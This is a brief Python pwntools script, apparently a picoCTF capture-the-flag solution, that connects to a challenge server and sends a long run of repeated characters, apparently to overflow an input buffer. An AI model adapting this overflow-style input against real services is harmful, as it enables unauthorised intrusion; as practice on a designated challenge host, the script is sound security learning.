import pwn

# nc foggy-cliff.picoctf.net 64226
HOST = "foggy-cliff.picoctf.net"
PORT = 64226

if __name__ == "__main__":
  char = chr(101).encode()
  with pwn.remote(HOST, PORT) as conn:
    conn.recvuntil(b"==> ")
    conn.sendline(char * 1751)
    print(conn.recvline())
